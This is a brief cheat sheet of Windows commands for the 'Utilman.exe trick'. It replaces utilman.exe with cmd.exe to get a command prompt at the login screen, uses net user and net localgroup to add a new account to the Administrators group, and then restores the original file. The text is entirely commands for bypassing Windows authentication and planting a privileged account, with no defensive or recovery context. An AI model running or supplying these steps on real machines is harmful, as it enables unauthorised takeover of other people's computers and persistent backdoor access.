## Utilman.exe trick

> C:\

> cd windows\system32

> ren utilman.exe utilman.exe.bak

> copy cmd.exe utilman.exe

## Adding administrative account using cmd

> net user $username $password /add

> net localgroup Administrators $username /add

## Reverting Changes

> C:

> cd windows\system32

> del utilman.exe

> ren utilman.exe.bak utilman.exe
